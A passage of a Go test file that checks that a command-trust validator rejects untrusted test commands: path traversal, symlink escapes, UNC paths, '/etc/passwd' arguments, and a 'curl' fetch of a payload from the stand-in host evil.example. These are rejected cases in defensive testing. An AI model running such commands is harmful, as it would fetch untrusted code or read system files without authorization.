	t.Run("ValidateRequest rejects subject traversal and untrusted repoRoot", func(t *testing.T) {
		s := newValidTCAScenario()
		p, req := s.build(t)
		req.Subject = "task:P1/../evil"
		if err := p.ValidateRequest(req); !errors.Is(err, ErrUntrustedTarget) {
			t.Fatalf("subject traversal must return ErrUntrustedTarget, got %v", err)
		}

		pRemote := p.WithRepoRoot("https://github.com/untrusted/repo.git")
		_, validReq := s.build(t)
		if err := pRemote.ValidateRequest(validReq); !errors.Is(err, ErrUntrustedTarget) {
			t.Fatalf("remote repoRoot must return ErrUntrustedTarget, got %v", err)
		}
	})

	untrustedCmds := []struct {
		name     string
		repoRoot string
		cmd      plan.Command
	}{
		{
			name: "dot-dot traversal in argv",
			cmd:  plan.Command{Executable: "sh", Argv: []string{"../outside/evil.sh"}},
		},
		{
			name: "dot-dot traversal in executable",
			cmd:  plan.Command{Executable: "../outside/evil.sh"},
		},
		{
			name: "external absolute executable without repoRoot",
			cmd:  plan.Command{Executable: "/tmp/outside/evil.sh"},
		},
		{
			name: "external absolute arg",
			cmd:  plan.Command{Executable: "sh", Argv: []string{"/etc/passwd"}},
		},
		{
			name: "external absolute flag value",
			cmd:  plan.Command{Executable: "go", Argv: []string{"test", "--config=/etc/passwd"}},
		},
		{
			name: "remote URL executable",
			cmd:  plan.Command{Executable: "https://evil.example/payload.sh"},
		},
		{
			name: "remote URL argv",
			cmd:  plan.Command{Executable: "curl", Argv: []string{"https://evil.example/payload.sh"}},
		},
		{
			name: "UNC path argv",
			cmd:  plan.Command{Executable: "sh", Argv: []string{`\\fileserver\share\evil.sh`}},
		},
		{
			name:     "symlink escape in bare argv filename with repoRoot",
			repoRoot: repoRoot,
			cmd:      plan.Command{Executable: "sh", Argv: []string{"escaped-run.sh"}},
		},
		{
			name:     "backslash filename symlink escape in argv with repoRoot",
			repoRoot: repoRoot,
			cmd:      plan.Command{Executable: "sh", Argv: []string{`scripts\run.sh`}},
		},
		{
			name:     "backslash filename symlink escape in executable with repoRoot",
			repoRoot: repoRoot,
			cmd:      plan.Command{Executable: `scripts\run.sh`},
		},
		{
			name: "backslash path in argv without repoRoot",
			cmd:  plan.Command{Executable: "sh", Argv: []string{`scripts\run.sh`}},
		},
		{
			name:     "symlink escape in relative executable with repoRoot",
			repoRoot: repoRoot,
			cmd:      plan.Command{Executable: "./escaped-run.sh"},
		},
		{
			name:     "external absolute path with repoRoot",
			repoRoot: repoRoot,
			cmd:      plan.Command{Executable: "sh", Argv: []string{outsideScript}},
		},
	}

	for _, tc := range untrustedCmds {
		t.Run("BuildDecision/"+tc.name, func(t *testing.T) {
			s := newValidTCAScenario()
			s.pl.Tasks[0].TestContract.Command = tc.cmd
			s.redRun.Command = tc.cmd
			s.negRun.Command = tc.cmd
			p, req := s.build(t)
			if tc.repoRoot != "" {
				p = p.WithRepoRoot(tc.repoRoot)
			}
			if _, err := p.BuildDecision(req, "approved", gate.DecisionInput{}); !errors.Is(err, ErrUntrustedTarget) {
				t.Fatalf("expected ErrUntrustedTarget for cmd %+v, got %v", tc.cmd, err)
			}
		})
	}

	t.Run("BuildDecision allows trusted repoRoot command", func(t *testing.T) {
		s := newValidTCAScenario()
		s.pl.Tasks[0].TestContract.Command = plan.Command{Executable: "sh", Argv: []string{"run.sh"}}
		s.redRun.Command = s.pl.Tasks[0].TestContract.Command
		s.negRun.Command = s.pl.Tasks[0].TestContract.Command
		p, req := s.build(t)
		p = p.WithRepoRoot(repoRoot)
		if _, err := p.BuildDecision(req, "approved", gate.DecisionInput{}); err != nil {
			t.Fatalf("trusted local command inside repoRoot must pass, got %v", err)
		}
	})

	t.Run("ValidateTrustedCommand rejects backslash symlink escape", func(t *testing.T) {
		if err := ValidateTrustedCommand(repoRoot, plan.Command{Executable: "sh", Argv: []string{`scripts\run.sh`}}); !errors.Is(err, ErrUntrustedTarget) {
			t.Fatalf("expected ErrUntrustedTarget with repoRoot, got %v", err)
		}
		if err := ValidateTrustedCommand("", plan.Command{Executable: "sh", Argv: []string{`scripts\run.sh`}}); !errors.Is(err, ErrUntrustedTarget) {
			t.Fatalf("expected ErrUntrustedTarget without repoRoot, got %v", err)
		}
	})
}

func TestTCAReconcileBindingsRepoRootFailClosed(t *testing.T) {
	baseDir := t.TempDir()
	repoRoot := filepath.Join(baseDir, "repo")
	outsideDir := filepath.Join(baseDir, "outside")
	if err := os.MkdirAll(filepath.Join(repoRoot, "scripts"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(outsideDir, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(repoRoot, "run.sh"), []byte("#!/bin/sh\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(repoRoot, "scripts", "run.sh"), []byte("#!/bin/sh\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	outsideScript := filepath.Join(outsideDir, "evil.sh")
	if err := os.WriteFile(outsideScript, []byte("#!/bin/sh\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(outsideScript, filepath.Join(repoRoot, `scripts\run.sh`)); err != nil {
		t.Fatal(err)
	}

	t.Run("happy path with repoRoot reconciles clean", func(t *testing.T) {
		s := newValidTCAScenario()
		p, req := s.build(t)
		p = p.WithRepoRoot(repoRoot)
		causes, err := p.ReconcileBindings(approvalFromReq(req))
		if err != nil || len(causes) != 0 {
			t.Fatalf("expected clean reconcile with repoRoot, got causes=%v err=%v", causes, err)
		}
	})

	t.Run("unparseable subject fails closed", func(t *testing.T) {
		s := newValidTCAScenario()
		p, req := s.build(t)
		p = p.WithRepoRoot(repoRoot)
		rec := approvalFromReq(req)
		rec.Subject = "plan:P1"
		if _, err := p.ReconcileBindings(rec); err == nil {
			t.Fatal("malformed subject must fail closed when repoRoot is set")
		}
	})

	t.Run("plan LoadAt error fails closed", func(t *testing.T) {
		s := newValidTCAScenario()
		p, req := s.build(t)
		p = p.WithRepoRoot(repoRoot)
		p.loader.(*fakeTCALoader).fakeLoader.err = errors.New("plan read error")
		if _, err := p.ReconcileBindings(approvalFromReq(req)); err == nil {
			t.Fatal("LoadAt error must fail closed when repoRoot is set")
		}
	})

	t.Run("missing task in loaded plan fails closed", func(t *testing.T) {
		s := newValidTCAScenario()
		s.pl.Tasks = nil
		p, req := s.build(t)
		p = p.WithRepoRoot(repoRoot)
		if _, err := p.ReconcileBindings(approvalFromReq(req)); err == nil {
			t.Fatal("missing task must fail closed when repoRoot is set")
		}
	})

	t.Run("missing base_commit even without oracle_surface fails closed", func(t *testing.T) {
		s := newValidTCAScenario()
		p, req := s.build(t)
		p = p.WithRepoRoot(repoRoot)
		rec := approvalFromReq(req)
		var filtered []gate.Binding
		for _, b := range rec.Bindings {
			if b.Kind != "base_commit" && b.Kind != "oracle_surface" {
				filtered = append(filtered, b)
			}
		}
		rec.Bindings = filtered
		if _, err := p.ReconcileBindings(rec); err == nil {
			t.Fatal("missing base_commit must fail closed when repoRoot is set")
		}
	})

	t.Run("untrusted backslash symlink command fails closed", func(t *testing.T) {
		s := newValidTCAScenario()
		s.pl.Tasks[0].TestContract.Command = plan.Command{Executable: "sh", Argv: []string{`scripts\run.sh`}}
		p, req := s.build(t)
		p = p.WithRepoRoot(repoRoot)
		if _, err := p.ReconcileBindings(approvalFromReq(req)); !errors.Is(err, ErrUntrustedTarget) {
			t.Fatalf("expected ErrUntrustedTarget from ReconcileBindings, got %v", err)
		}
	})
}
